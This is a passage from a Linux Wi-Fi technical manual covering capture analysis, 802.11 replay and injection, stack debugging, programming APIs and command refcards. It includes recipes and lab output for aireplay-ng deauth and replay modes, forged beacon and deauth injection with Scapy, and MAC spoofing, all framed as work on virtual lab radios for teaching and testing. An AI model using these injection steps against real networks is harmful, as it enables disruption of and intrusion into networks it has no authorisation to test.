reordercap all.pcapng sorted.pcapng
tshark -r cap.pcap -x | text2pcap -q - fromhex.pcap    # hex dump -> pcap
```

The lab's decode run exercises all of these end to end (`capture-decode.txt`):
`reordercap` reports "678 frames, 0 out of order", and `text2pcap` rebuilds a
one-frame pcap from a `tshark -x` hex dump.

### Programmatic analysis

For scripted analysis, read the pcap directly rather than parse tshark text:

- **Scapy** — `rdpcap("cap.pcap")` returns a list of frames; `p[Dot11]`,
  `p.haslayer(Dot11Beacon)`, `p[Dot11].addr2` etc. `replay-scapy.py` (§20.2) and
  the repo's `beacon-sniff.py`/`wifi-monitor.py` (Chapter 21) use this.
- **pyshark** — a Python wrapper over tshark's dissectors
  (`pyshark.FileCapture("cap.pcap", display_filter="eapol")`); heavier but gives
  you Wireshark's full field tree.

## 20.2 Replaying 802.11 traffic

![Figure 20.1: the capture-and-replay lab on mac80211_hwsim — capture on mon0, replay back through it, observe on mon1](diagrams/ch20-replay-lab.svg)

The honest picture first. **You cannot bit-exactly "replay a session" on 802.11
the way you can replay a TCP stream.** Three mechanisms defeat naive replay — and
they are features:

- **Sequence numbers** — mac80211 and receivers track per-source sequence
  numbers and drop duplicates (§10.6.5).
- **CCMP/GCMP packet numbers (PN)** — every encrypted frame carries a
  monotonically increasing PN; a receiver with the key rejects a replayed PN
  outright. This is the anti-replay guarantee of WPA2/WPA3.
- **EAPOL key replay counters** — the handshake has its own counter; a replayed
  handshake message is ignored (this is the mechanism KRACK abused and patched
  stacks now resist, §18.7).

So "replay" on Wi-Fi means one of five concrete things, in rough order of how
faithful it is:

| # | What you replay | How | Works? |
|---|---|---|---|
| (a) | a radiotap pcap out a monitor VIF | `tcpreplay -i mon0 cap.pcap` | **no on Linux** — DLT caveat below |
| (b) | aircrack replay/interactive/ARP modes | `aireplay-ng -2/-3 …` | yes (against WEP/your own AP) |
| (c) | selected frames re-injected | `rdpcap` → edit → `sendp` (Scapy) | **yes** |
| (d) | a capture fed back for analysis | re-read the file, or inject into a hwsim radio | yes |
| (e) | the decrypted/derived data | decrypt (§17.5), then replay the plaintext over IP | yes, out of band |

### (a) tcpreplay — and the DLT caveat

tcpreplay is installed in the lab, but it **cannot replay an 802.11+radiotap
capture out a monitor interface**. It is built for Ethernet-style link types;
handed a DLT-127 (radiotap) file it refuses (real lab output,
`replay-tcpreplay.txt`):

```text
$ tcpreplay -i mon0 --topspeed /tmp/wifi/mgmt.pcap
Warning: Unsupported physical layer type 0x0323 on mon0. Maybe it works…
Fatal Error: Unable to process unsupported DLT type:
             802.11 plus radiotap header (0x7f)
```

With the live AP stopped and mon1 observing, **zero** frames are seen —
tcpreplay injected nothing. The takeaway: for 802.11 replay on Linux, use Scapy
or aireplay-ng, **not** tcpreplay. (tcpreplay is fine for the *Ethernet* frames a
managed interface produces, just not for raw 802.11.)

### (b) aireplay-ng modes

aireplay-ng replays at the 802.11 layer and is the classic tool (catalog §19.3).
Its replay-relevant modes, **against your own lab AP only**:

| Mode | Flag | Purpose |
|---|---|---|
| deauth | `-0` | inject deauth (forces a re-handshake; §18.2) |
| fake auth | `-1` | associate to a (WEP) AP to enable injection |
| interactive replay | `-2` | capture a frame matching a filter, edit, re-send |
| ARP-request replay | `-3` | capture an ARP, replay it to generate WEP IVs |

Modes `-2`/`-3` are the historical WEP-IV-generation attack (§18.3); they
illustrate replay but target a cipher no one should still run.

### (c) Scapy re-injection (the portable path)

Read a pcap, pick frames, rebuild each with a fresh TX radiotap header, and
`sendp()` them on a monitor VIF. `replay-scapy.py` does exactly this:

<!-- include-code: python ../examples/capture/replay-scapy.py -->

### A concrete lab recipe

`examples/capture/run.sh` (§17.8) ends with the replay demo on two monitor
radios over the shared hwsim medium. With the live AP **stopped**, mon1 hears
*only* what is injected, so the result is unambiguous (`replay-scapy.txt`):

```text
$ python3 -I examples/capture/replay-scapy.py /tmp/wifi/lab-wifi.pcap mon0 20
read 338 frames, 244 management, replaying 20
re-injected 20 management frames on mon0
$ python3 -I examples/capture/inject-scapy.py mon0
injected 5 forged beacons (SSID lab-forged) on mon0
injected 3 forged deauth frames on mon0

# what mon1 heard (tshark on the observer capture):
     19 0x0008  6c61622d636170       <- the 19 replayed "lab-cap" beacons
      5 0x0008  6c61622d666f72676564 <- the 5 forged "lab-forged" beacons
      3 0x000c                       <- the 3 forged deauths
```

The replayed beacons (`lab-cap`) and the freshly forged ones (`lab-forged`) both
land on mon1 — replay (c) and injection (§17.3) demonstrated and *observed*,
while (a) tcpreplay produced nothing. That contrast is the chapter's point.

### (d) replay into the stack, (e) replay the data

To feed a capture back into the Linux stack for analysis you do not transmit at
all — re-read the file with tshark/Scapy, or (for integration testing) inject it
into a hwsim radio and let a real `wpa_supplicant`/`hostapd` process it. To
"replay a session's data" you must first **decrypt** it (§17.5, needs the key and
the handshake) and then replay the resulting IP payloads over a normal socket —
at which point it is no longer an 802.11 exercise. Against WPA3/PMF none of
(a)–(d) recover a session, by design (§17.5).

## 20.3 Debugging and testing the stack

When the problem is the stack — not the capture — these are the instruments.
(The original Chapter 20 table, kept and expanded.)

| Technique | How |
|---|---|
| Live link state | `iw dev wlan0 link`, `iw dev wlan0 station dump`, `wavemon` |
| nl80211 events | `iw event -f -t` (deauth reasons, roams, scan-done, regulatory) |
| Driver/firmware messages | `dmesg -w`, `journalctl -k -f`; `ethtool -i wlan0` for versions |
| Supplicant debug | `wpa_supplicant -dd -i wlan0 -c …`; `wpa_cli status verbose`; iwd `iwmon` |
| mac80211 tracing | `trace-cmd record -e mac80211 -e cfg80211`; `/sys/kernel/debug/ieee80211/phy0/` |
| Dynamic debug | `echo 'module mac80211 +p' > /sys/kernel/debug/dynamic_debug/control` |
| Regulatory | `iw reg get`; `dmesg \| grep -i regulatory`; `CONFIG_CFG80211_*` |
| No hardware | `modprobe mac80211_hwsim radios=2` — the whole stack, no RF (§17.8, §11) |
| Capture | monitor mode + `tcpdump`/Wireshark; decode radiotap and `wlan` (§17, §20.1) |

### mac80211 tracing and debugfs

mac80211 and cfg80211 define a rich set of **trace events**. Record every event
during a reproduction:

```sh
trace-cmd record -e mac80211 -e cfg80211 -- sleep 5
trace-cmd report | less
# or raw:
echo 1 > /sys/kernel/debug/tracing/events/mac80211/enable
cat /sys/kernel/debug/tracing/trace_pipe
```

The **debugfs tree** `/sys/kernel/debug/ieee80211/phyN/` exposes per-PHY and
per-station state: `statistics/`, `netdev:wlanN/stations/<mac>/` (rates,
rx/tx_packets, last activity, `rc_stats_csv`), TXQ/AQL/airtime knobs, and keys.
The stack chapter (§10.6.10) maps the tree; for debugging, it is where you read
"did the station actually associate, and at what rate".

### Dynamic debug and the daemons

**Dynamic debug** turns on `pr_debug()` lines in a module without a rebuild:

```sh
mount -t debugfs none /sys/kernel/debug 2>/dev/null
echo 'module mac80211 +p'  > /sys/kernel/debug/dynamic_debug/control
echo 'module cfg80211 +p'  > /sys/kernel/debug/dynamic_debug/control
echo 'file net/mac80211/mlme.c +p' > /sys/kernel/debug/dynamic_debug/control   # narrow
dmesg -w
```

The **supplicant/AP** are the richest source for the connection state machine:

```sh
wpa_supplicant -dd -i wlan0 -c wpa.conf     # -d once, -dd twice (very verbose)
hostapd -dd hostapd.conf                    # AP side: assoc, EAPOL, deauth
wpa_cli -i wlan0 status verbose             # current SME/4-way/key state
busctl monitor net.connman.iwd              # iwd over D-Bus, or: iwmon
```

Grepping the supplicant log for `SME|Trying to auth|Associat|WPA:|PTK|GTK|
CTRL-EVENT-CONNECTED` reconstructs the whole auth→assoc→4-way sequence (the lab's
`stack-assoc` probe does this; §10.8.1).

### Testing: selftests, the hwsim test suite, wmediumd

- **Kernel selftests** — `tools/testing/selftests/` includes a wireless suite
  (e.g. `net/mac80211`), and `virtme-ng` (what the lab uses, §11, §15.13) boots a
  freshly built kernel with `mac80211_hwsim` to exercise it with no hardware.
- **hostap's hwsim test suite** — the `wpa_supplicant`/`hostapd` source ships a
  large **Python test framework** under `tests/hwsim/` that stands up multiple
  `mac80211_hwsim` radios and drives real WPA2/WPA3/SAE/OWE/PMF/FT scenarios end
  to end. It is the authoritative regression suite for the daemons.
- **wmediumd** — a userspace daemon that models the **medium** between hwsim
  radios (path loss, per-link SNR, packet loss), so tests can simulate distance,
  hidden nodes and interference that the default "everyone hears everyone" hwsim
  medium cannot. Pair it with hwsim for realistic multi-node topologies.
- **Fuzzing / regression** — protocol fuzzers and the attack-replay tools of
  §18–19 (mdk4, the FragAttacks/KRACK test scripts) drive negative testing; run
  them only against your own lab radios (§18.8).

### A troubleshooting table (symptom → tool → fix)

| Symptom | Tool to confirm | Fix |
|---|---|---|
| no interface at all | `rfkill list`, `dmesg` | `rfkill unblock wifi`; load the driver/firmware |
| `firmware: failed to load` | `dmesg`, `ethtool -i` | install the `linux-firmware` blob for the chip |
| channels missing / TX refused | `iw reg get`, `iw list` | set the regulatory domain (`iw reg set XX`); check `CONFIG_CFG80211_*` |
| AP won't beacon for ~1 min | `iw event`, `hostapd -dd` | DFS CAC on a radar channel — wait, or pick a non-DFS channel |
| `set channel` → EBUSY (-16) | `iw dev` | bring down the other VIF on that PHY (§17.1) |
| high latency / jitter | `iw dev wlan0 get power_save` | `iw dev wlan0 set power_save off` |
| monitor keeps retuning | `iw event` | `nmcli dev set wlan0 managed no`, or `airmon-ng check kill` (§17.1) |
| associates then drops | `wpa_supplicant -dd`, deauth reason (§20.1) | read the reason code; PSK mismatch, PMF mismatch, or AP load |
| can't decrypt in Wireshark | check `eapol` is in the file (§20.1) | capture the 4-way handshake; WPA3/SAE cannot be decrypted (§17.5) |

# 21. Programming

![Figure 21.1: choosing a Wi-Fi programming interface on Linux](diagrams/ch21-apis.svg)

## 21.1 Choosing an API

| You want to… | Use | From |
|---|---|---|
| Configure/scan/connect at the kernel API | **nl80211** over netlink | C (`libnl`), Go (`mdlayher/wifi`), Rust (`nl80211`/`neli`) |
| Manage connections at a high level | **NetworkManager** or **iwd** D-Bus API | any D-Bus language (Node, Python, …) |
| Drive the supplicant | `wpa_supplicant` control socket | `wpa_cli`, any language over the UNIX socket |
| Capture/craft/inject raw frames | monitor mode + **radiotap** | Python (**Scapy**), C/C++ (**libpcap**) |

`nl80211` is the lowest-level, most capable path; D-Bus (NetworkManager/iwd) is
the easiest for application code; monitor-mode + Scapy/libpcap is the security and
survey path.

## 21.2 C — list PHYs and interfaces over nl80211 (libnl)

<!-- include-code: c ../examples/c/nl80211-dump.c -->

## 21.3 C++ — a monitor-mode frame survey (libpcap)

<!-- include-code: cpp ../examples/cpp/wifi-survey.cpp -->

## 21.4 Rust — interface and link info over nl80211

<!-- include-code: rust ../examples/rust/src/bin/wifi-info.rs -->

## 21.5 Go — scan and station info (mdlayher/wifi)

<!-- include-code: go ../examples/go/cmd/wifi-scan/main.go -->

## 21.6 Node.js — list Wi-Fi access points via NetworkManager (D-Bus)

<!-- include-code: javascript ../examples/nodejs/wifi-scan.mjs -->

## 21.7 Python — scan, a security monitor, and a frame sniffer

<!-- include-code: python ../examples/python/wifi-scan.py -->

<!-- include-code: python ../examples/python/beacon-sniff.py -->

## 21.8 Shell — recon, audit and a monitor-mode IDS

<!-- include-code: bash ../examples/shell/wifi-recon.sh -->

<!-- include-code: bash ../examples/shell/wifi-audit.sh -->

The security monitor (`wifi-monitor.py`, evil-twin/downgrade detection) and the
HCI-style monitor-mode IDS (`wifi-ids.sh`, deauth/beacon-flood detection) are
listed in §21.9; all of this code is in `examples/`.

## 21.9 The security toolkit

<!-- include-code: python ../examples/python/wifi-monitor.py -->

<!-- include-code: bash ../examples/shell/wifi-ids.sh -->

# 22. Kernel Development

The in-tree Wi-Fi code lives in `net/wireless/` (cfg80211, regulatory, nl80211),
`net/mac80211/` (the soft-MAC) and `drivers/net/wireless/<vendor>/`. A SoftMAC
driver registers an `ieee80211_hw` with mac80211 and implements `ieee80211_ops`
(`.tx`, `.start`, `.config`, `.add_interface`, `.sta_add`, …); a FullMAC driver
registers a `wiphy` with cfg80211 and implements `cfg80211_ops`.

- **Trees:** `wireless` (fixes) and `wireless-next` (features), maintained by the
  wireless subsystem; patches via the `linux-wireless` list.
- **Add a device ID:** for a USB chip, add the VID:PID to the driver's
  `usb_device_id` table; for PCIe, the `pci_device_id` table and often a firmware
  entry.
- **Test without hardware:** `mac80211_hwsim` creates virtual radios; combined
  with `hostapd` and `wpa_supplicant` and the kernel's `virt_wifi`, you can bring
  up a full AP+client in software, and the `hwsim`/`vwifi` test harnesses drive
  it in CI.
- **Debug:** `/sys/kernel/debug/ieee80211/phyN/`, cfg80211/mac80211 tracepoints,
  and `iw`/`iw event` as the user-space mirror of what the driver reports.

# 23. Links and Standards

- **IEEE 802.11** — the base standard and amendments (802.11-2020 rollup, plus
  ax/be/bn). The authoritative source.
- **Wi-Fi Alliance** — certification programs: Wi-Fi 4/5/6/6E/7, WPA2/WPA3, OWE,
  Easy Connect (DPP), Passpoint.
- **Linux wireless** — `wireless.docs.kernel.org`, the `linux-wireless` mailing
  list, and the `iw`/`cfg80211`/`mac80211` documentation in the kernel tree.
- **wpa_supplicant / hostapd** — w1.fi documentation and the `*.conf` manuals.
- **iwd** — `iwd.wiki.kernel.org`.
- **Regulatory** — the `wireless-regdb` repository and `iw reg` manual.
- **Security** — the KRACK (krackattacks.com), FragAttacks (fragattacks.com),
  Dragonblood and Kr00k papers; the aircrack-ng and hashcat documentation.

# Annex A. Glossary

**AKM** — Authentication and Key Management suite (PSK, SAE, 802.1X, OWE), named
in the RSN element. **AP** — Access Point. **A-MPDU/A-MSDU** — aggregated frame
formats. **BSS/BSSID** — Basic Service Set and its identifier (the AP's MAC).
**CAC** — Channel Availability Check (DFS). **CCMP** — AES counter-mode CBC-MAC
cipher (WPA2). **cfg80211** — kernel configuration/regulatory core.
**CSMA/CA** — carrier-sense multiple access with collision avoidance.
**DFS** — Dynamic Frequency Selection (radar avoidance). **DS** — Distribution
System. **DTIM/TIM** — (delivery) traffic indication map. **EAP/EAPOL** —
Extensible Authentication Protocol (over LAN). **EDCA** — enhanced distributed
channel access (QoS). **ESS** — Extended Service Set. **GCMP** — Galois/counter
cipher (WPA3). **GTK/PTK/PMK** — group/pairwise transient and pairwise master
keys. **HE/HT/VHT/EHT** — the 802.11ax/n/ac/be capability sets.
**IBSS** — independent BSS (ad-hoc). **IE** — information element.
**iwd** — iNet wireless daemon. **mac80211** — the soft-MAC layer.
**MCS** — modulation and coding scheme. **MIMO/MU-MIMO** — multiple-input
multiple-output. **MLO** — multi-link operation (Wi-Fi 7). **nl80211** — the
netlink Wi-Fi API. **OFDM/OFDMA** — orthogonal frequency-division
multiplexing/multiple access. **OWE** — opportunistic wireless encryption.
**PMF** — protected management frames (802.11w). **PMKID** — PMK identifier.
**PPDU** — PHY protocol data unit (the on-air frame). **RSN** — robust security
network. **RU** — resource unit (OFDMA). **SAE** — simultaneous authentication of
equals (WPA3). **SSID** — service set identifier (network name). **TWT** — target
wake time. **WDS** — wireless distribution system. **WEP/WPA/WPA2/WPA3** — the
security generations. **WIDS** — wireless intrusion-detection system.
**WPS** — Wi-Fi Protected Setup.


# Annex B. Command-Line Refcards

These cards summarize, one tool or tool family per sheet, the command-line tools
used with Wi-Fi on Linux in December 2026. They are meant to be printed and kept
next to the keyboard: Chapter 15 explains the tools and shows real lab output;
the cards list their options. Each card gives the purpose, the kernel/daemon
interface the tool uses, its package and status, a synopsis, then grouped tables
and a few recipes.

Versions checked in the lab image (`lab/wifi:7.3`, Debian 13 "trixie", Linux
7.3) against each tool's `--help` and man page: `iw` 6.9, `wpa_supplicant`/
`hostapd` 2.10 (the edition targets upstream 2.11), `iwd` 3.8, NetworkManager
1.52, `aircrack-ng` 1.7, `hcxdumptool`/`hcxtools` 6.3.5, `mdk4` 4.2, `reaver`/
`wash` 1.6.6, `bully` 1.4, `bettercap` 2.33, `hashcat` 6.2, `tcpdump` 4.99,
`tshark` 4.4, `tcpreplay` 4.5, Scapy 2.6. `wlan0` is a managed interface, `mon0`
a monitor interface, `phy0` the wiphy, `CC` an ISO 3166-1 country code, `<AP>`
and `<STA>` MAC addresses, `<ch>` a channel. `[x]` optional, `<x>` required,
`a|b` one of.

| Badge | Meaning |
|---|---|
| [current]{.ok} | maintained, the recommended tool in 2026 |
| [deprecated]{.dep} | legacy; cannot express modern features — use the nl80211 tool |
| [removed]{.rm} | gone from current distributions; listed with its replacement |
| [not packaged]{.tst} | documented but absent from Debian main (upstream or build) |
| [authorized testing only]{.warn} | capture/injection/attack: only on networks you own or may test |

| Card | Tools | Card | Tools |
|---|---|---|---|
| B.1 | `iw` (nl80211 front end) | B.12 | `reaver`, `bully`, `wash` (WPS) |
| B.2 | `wpa_supplicant`, `wpa_cli`, `wpa_passphrase` | B.13 | `mdk4` |
| B.3 | `iwd`, `iwctl` | B.14 | `bettercap` (Wi-Fi) |
| B.4 | NetworkManager, `nmcli`, `nmtui` | B.15 | `wifite` |
| B.5 | `rfkill`, `ip` (link & radio state) | B.16 | `kismet` |
| B.6 | `ethtool`, `macchanger` (driver & MAC) | B.17 | `tcpdump` (Wi-Fi) |
| B.7 | Regulatory: `iw reg`, kernel regdb | B.18 | `tshark`, `dumpcap` (Wi-Fi) |
| B.8 | Legacy WEXT: `iwconfig`, `iwlist` | B.19 | `editcap`, `mergecap`, `capinfos` |
| B.9 | `hostapd`, `hostapd_cli` | B.20 | `tcpreplay` (Wi-Fi) |
| B.10 | aircrack-ng suite | B.21 | Scapy 802.11 |
| B.11 | `hcxdumptool`, `hcxpcapngtool`, `hashcat` | B.22 | Which tool for which task |

Cards B.1–B.9 are the core stack (radio, station, AP, regulatory); B.10–B.16 are
security and offense tooling [authorized testing only]{.warn}; B.17–B.21 are
capture and analysis; B.22 is the task index.

::: {.refcard}

## B.1 iw — the nl80211 front end

**Purpose:** the primary tool for everything a radio does — enumerate PHYs and
interfaces, read capabilities, scan, set interface type/channel/TX-power, query
and set the regulatory domain, dump stations and surveys, watch events.
**Interface:** nl80211 (generic netlink), directly, no daemon. **Package:** `iw`.
**Status:** [current]{.ok} 6.9. `iw` is stateless: past association (WPA keys,
EAP) you need a supplicant (B.2/B.3). It does only open and legacy WEP itself.

```text
iw [OPTIONS] OBJECT COMMAND            # OBJECT = dev <if> | phy <phy> | reg
iw dev <if> <cmd>      iw phy <phy> <cmd>      iw reg <cmd>
```

### Enumerate and capabilities

| Command | Effect |
|---|---|
| `iw dev` | interfaces, their type, channel, MAC |
| `iw list` / `iw phy <phy> info` | all wiphy capabilities (bands, HT/VHT/HE/EHT, combos) |
| `iw phy <phy> channels` | per-channel allowed widths, DFS, TX-power |
| `iw dev <if> info` | type, channel, txpower, MAC of one interface |

### Interfaces

| Command | Effect |
|---|---|
| `iw phy <phy> interface add mon0 type monitor` | add a monitor vif |
| `iw dev <if> interface add <name> type <t>` | `managed`, `monitor`, `mesh`, `__ap`, `ibss` |
| `iw dev <if> set type <t>` | change type (interface down first) |
| `iw dev <if> del` | delete an interface |

### Scan, link, stations

| Command | Effect |
|---|---|
| `iw dev <if> scan` | active scan (needs root, up) |
| `iw dev <if> scan trigger` / `dump` | trigger, then read cached results |
| `iw dev <if> link` | current BSS: SSID, signal, bitrate |
| `iw dev <if> station dump` | per-peer rate/MCS/signal/bytes |
| `iw dev <if> survey dump` | per-channel noise/busy time |

### Channel, power, connect, events

| Command | Effect |
|---|---|
| `iw dev <if> set channel <ch> [HT20\|HT40+\|HT40-]` | tune channel/width |
| `iw dev <if> set freq <MHz> [width]` | tune by frequency |
| `iw dev <if> set txpower fixed <mBm>` | e.g. `1500` = 15 dBm (regdb permitting) |
| `iw dev <if> set power_save off` | disable PS (latency) |
| `iw dev <if> connect [-w] "SSID" [<freq>]` | open/WEP connect (`-w` wait); `disconnect` |
| `iw reg get` / `iw reg set <CC>` | regulatory (see B.7) |
| `iw event -f -t` | live nl80211 events (scan, deauth, roam); `-f` freq, `-t` time |

### Recipes

```sh
iw phy phy0 info | sed -n '/Frequencies/,/valid interface/p'   # channels + DFS
iw dev wlan0 scan | grep -E 'SSID|signal|freq|RSN|SAE'         # quick survey
iw phy phy0 interface add mon0 type monitor && ip link set mon0 up
iw dev wlan0 station dump | grep -E 'signal|tx bitrate|rx bitrate'
```

### Pitfalls

- Change `type` only with the interface down (`ip link set <if> down`).
- On `mac80211_hwsim` signal and bitrate are synthetic — plumbing, not quality.
- `iw` cannot do WPA/WPA2/WPA3: use a supplicant for anything but open/WEP.
:::

::: {.refcard}

## B.2 wpa_supplicant / wpa_cli / wpa_passphrase

**Purpose:** the station daemon — WPA2-PSK, WPA3-SAE, OWE, 802.1X/EAP and
roaming. **Interface:** nl80211 to the kernel; a UNIX control socket
(`ctrl_interface=`) or D-Bus (`-u`) for clients. **Package:** `wpasupplicant`
(Debian), `wpa_supplicant` (Fedora/Arch). **Status:** [current]{.ok} 2.11.
`wpa_cli` is its client; `wpa_passphrase` makes a hashed-PSK `network={}` block.

```text
wpa_supplicant -i wlan0 -c /etc/wpa_supplicant/wlan0.conf [-D nl80211] [-B]
wpa_passphrase "SSID" "passphrase" >> wlan0.conf   # hashed-PSK network block
wpa_cli -i wlan0 <command>                          # or interactive: wpa_cli
```

### Daemon options

| Option | Effect |
|---|---|
| `-i <if>` / `-c <file>` | interface / config file |
| `-D nl80211` | driver backend (default nl80211) |
| `-B` | run in background (daemonize) |
| `-d` / `-dd` | debug / more debug (foreground) |
| `-u` | enable the D-Bus interface (`fi.w1.wpa_supplicant1`) |
| `-P <file>` | write a PID file |

### key_mgmt (per network={} block)

| Value | Mode | Extra keys |
|---|---|---|
| `NONE` | open / static WEP | `wep_key0=` for WEP |
| `WPA-PSK` | WPA2 Personal | `psk="…"` or 64-hex |
| `SAE` | WPA3 Personal | `psk="…"`, `ieee80211w=2` |
| `OWE` | enhanced open | `ieee80211w=2` |
| `WPA-EAP` | Enterprise 802.1X | `eap=`, `identity=`, `password=`, … |
| `FT-PSK`/`FT-SAE`/`FT-EAP` | 802.11r fast transition | add to base mode |

`ieee80211w`: `0` off, `1` optional, `2` required (mandatory for SAE/OWE).
`proto=RSN` (WPA2/3) vs `WPA` (WPA1).

### wpa_cli commands

| Group | Commands |
|---|---|
| Discover | `scan`, `scan_results`, `bss <n>` |
| Networks | `add_network`, `set_network <id> <k> <v>`, `select_network <id>`, `enable_network`/`disable_network`/`remove_network`, `list_networks` |
| State | `status [verbose]`, `list_interfaces`, `signal_poll`, `mib` |
| Control | `reconfigure`, `reassociate`, `reattach`, `roam <BSSID>`, `disconnect`, `save_config`, `terminate` |
| WPS/SAE | `wps_pbc`, `wps_pin <bssid> <pin>`, `sae_groups` |

### Recipes

```sh
wpa_passphrase "home" "s3cret" > wlan0.conf
wpa_supplicant -B -i wlan0 -c wlan0.conf -D nl80211
wpa_cli -i wlan0 status verbose          # BSSID, key_mgmt, pairwise, ip
wpa_cli -i wlan0 add_network             # -> id N; then set_network N ...
```

### Pitfalls

- A config with a plaintext PSK must be mode 600; prefer `wpa_passphrase`.
- `reconfigure` reloads the file; `save_config` needs `update_config=1`.
- EAP needs CA cert pinning (`ca_cert=`) — never set `tls_disable_*` in the wild.
:::

::: {.refcard}

## B.3 iwd / iwctl

**Purpose:** `iwd` (iNet wireless daemon, Intel) — a lean supplicant with no
hand-written configs, a first-class D-Bus API, its own network store and a
built-in DHCP client. **Interface:** nl80211 to the kernel; D-Bus
(`net.connman.iwd`) to clients. **Package:** `iwd`. **Status:** [current]{.ok}
3.8. `iwctl` is the client; `iwmon` traces iwd's nl80211 traffic.

```text
iwctl                                   # interactive shell
iwctl [--passphrase <p>] <object> <device> <command> [args]
iwctl station wlan0 connect "SSID"      # one-shot
```

### Adapters and devices

| Command | Effect |
|---|---|
| `adapter list` | physical adapters |
| `device list` | wireless devices and mode |
| `device <d> set-property Powered on` | power the device |
| `device <d> set-property Mode <station\|ap\|ad-hoc>` | switch mode |

### Station: scan and connect

| Command | Effect |
|---|---|
| `station <d> scan` | trigger a scan |
| `station <d> get-networks` | visible networks (name, security, signal) |
| `station <d> connect "SSID"` | connect (prompts for passphrase) |
| `station <d> connect-hidden "SSID"` | connect to a hidden SSID |
| `station <d> disconnect` | disconnect |
| `station <d> show` | state, signal, security, IP |

### Known networks and AP

| Command | Effect |
|---|---|
| `known-networks list` | saved networks |
| `known-networks "SSID" forget` | delete a saved network |
| `ap <d> start "SSID" <psk>` | start a simple AP |
| `ap <d> start-profile <name>` / `ap <d> stop` | profile AP / stop |

### Provisioning files

| File | Content |
|---|---|
| `/var/lib/iwd/<ssid>.psk` | `[Security]` `Passphrase=…` (PSK) |
| `/var/lib/iwd/<ssid>.open` | open network |
| `/var/lib/iwd/<ssid>.8021x` | EAP (Enterprise) settings |

### Recipes

```sh
iwctl --passphrase "s3cret" station wlan0 connect "home"
iwctl station wlan0 show              # state + IPv4 once DHCP completes
printf '[Security]\nPassphrase=s3cret\n' > /var/lib/iwd/home.psk
```

### Pitfalls

- NetworkManager can drive `iwd` as a backend — do not run both as managers.
- `iwd` owns DHCP itself (`EnableNetworkConfiguration=true` in `main.conf`).
- AP mode and the widest EAP matrix still belong to hostapd/wpa_supplicant.
:::

::: {.refcard}

## B.4 NetworkManager / nmcli / nmtui

**Purpose:** the desktop/server connection manager — drives a supplicant
(`wpa_supplicant` by default, or `iwd`), runs DHCP/DNS, stores connection
*profiles*. **Interface:** nl80211 indirectly (through its backend); its D-Bus
API (`org.freedesktop.NetworkManager`). **Package:** `network-manager` (Debian),
`NetworkManager` (Fedora/Arch). **Status:** [current]{.ok} 1.52. `nmcli` is the
CLI, `nmtui` the ncurses TUI.

```text
nmcli [OPTIONS] OBJECT { COMMAND | help }
nmcli -f FIELDS -t -e no OBJECT COMMAND    # script-friendly (fields, terse)
```

### Radio and devices

| Command | Effect |
|---|---|
| `nmcli radio wifi [on\|off]` | query/toggle the Wi-Fi radio |
| `nmcli device status` | all devices and their state |
| `nmcli device wifi list [--rescan yes]` | visible APs: SSID, signal, security, chan |
| `nmcli device wifi rescan` | force a rescan |
| `nmcli device set <if> managed no` | hand the interface back to the user |

### Connect

| Command | Effect |
|---|---|
| `nmcli device wifi connect "SSID" password "p"` | connect (creates a profile) |
| `nmcli --ask device wifi connect "SSID"` | prompt (also for 802.1X) |
| `nmcli device wifi hotspot ifname wlan0 ssid AP password "p"` | quick soft-AP |

### Profiles (connection)

| Command | Effect |
|---|---|
| `nmcli connection show [name]` | list / show a profile |
| `nmcli connection up`/`down`/`delete <name>` | activate / stop / remove |
| `nmcli connection modify <name> <setting> <val>` | edit a profile |

### Security settings (`802-11-wireless-security`)

| Key | Values |
|---|---|
| `wifi-sec.key-mgmt` | `wpa-psk` (WPA2), `sae` (WPA3), `owe`, `wpa-eap` |
| `wifi-sec.psk` | passphrase |
| `wifi.cloned-mac-address` | `random`, `stable`, or a MAC (randomization) |

### Recipes

```sh
nmcli -f SSID,SECURITY,CHAN,SIGNAL dev wifi list
nmcli con add type wifi ifname wlan0 ssid home \
  wifi-sec.key-mgmt sae wifi-sec.psk "s3cret"
nmcli con modify home wifi.cloned-mac-address random
```

### Pitfalls

- `device set <if> managed no` before using `iw`/`wpa_supplicant` by hand.
- `--ask` keeps secrets off the command line (and out of shell history).
:::

::: {.refcard}

## B.5 rfkill / ip (link and radio state)

**Purpose:** `rfkill` lists and toggles the soft (software) and hard (physical
switch) radio blocks the kernel tracks; `ip` (iproute2) brings interfaces up/down
and manages addresses — the modern replacement for `ifconfig`. **Interface:**
`rfkill` via `/dev/rfkill` + `/sys/class/rfkill/`; `ip` via rtnetlink.
**Package:** `rfkill`, `iproute2`. **Status:** [current]{.ok}. A soft-blocked
radio refuses everything, so `rfkill list` is the first check when a radio
"does nothing".

### rfkill

| Command | Effect |
|---|---|
| `rfkill list [wifi]` | every block (or just Wi-Fi), soft and hard |
| `rfkill block wifi` / `rfkill unblock wifi` | soft-block / unblock by type |
| `rfkill block <id>` / `unblock <id>` | one device by index |
| `rfkill event` | watch block/unblock events |
| `rfkill --output ID,TYPE,SOFT,HARD` | choose columns |

### ip (link and address)

| Command | Effect |
|---|---|
| `ip link set wlan0 up` / `down` | bring the interface up/down |
| `ip link show wlan0` | state, MAC, MTU |
| `ip addr show wlan0` | addresses |
| `ip link set wlan0 address <MAC>` | set the MAC (interface down first) |

### Recipes

```sh
rfkill list                               # Soft blocked / Hard blocked per radio
rfkill unblock wifi && ip link set wlan0 up
ip -brief link show                       # one line per interface
```

### Pitfalls

- `Hard blocked: yes` clears only with the physical switch/BIOS — not from
  software (and not reproducible on `mac80211_hwsim`).
- Bring the interface down before `set type`, `set address` or mode changes.
:::

::: {.refcard}

## B.6 ethtool / macchanger (driver and MAC)

**Purpose:** `ethtool -i` reports the driver, firmware and bus behind an
interface; `macchanger` views and changes (including randomizes) a MAC address.
**Interface:** `ethtool` via the ethtool ioctl/netlink; `macchanger` via netlink.
**Package:** `ethtool`, `macchanger`. **Status:** [current]{.ok}.

### ethtool (identify the hardware)

| Command | Effect |
|---|---|
| `ethtool -i wlan0` | driver, firmware version, bus-info |
| `ethtool wlan0` | link settings (limited for Wi-Fi) |
| `ethtool -S wlan0` | driver statistics (if exported) |
| `readlink /sys/class/net/wlan0/device/driver` | the bound driver (alt.) |
| `lspci -k` / `lsusb` | chipset + kernel driver (PCI/USB) |

### macchanger (change the MAC)

| Option | Effect |
|---|---|
| `macchanger -s wlan0` | show current and permanent MAC |
| `macchanger -r wlan0` | fully random MAC |
| `macchanger -a wlan0` | random MAC, same vendor (OUI) |
| `macchanger -A wlan0` | random MAC, random vendor |
| `macchanger -p wlan0` | reset to the permanent (hardware) MAC |
| `macchanger -m <MAC> wlan0` | set a specific MAC |

### Recipes

```sh
ethtool -i wlan0                          # driver + firmware
ip link set wlan0 down
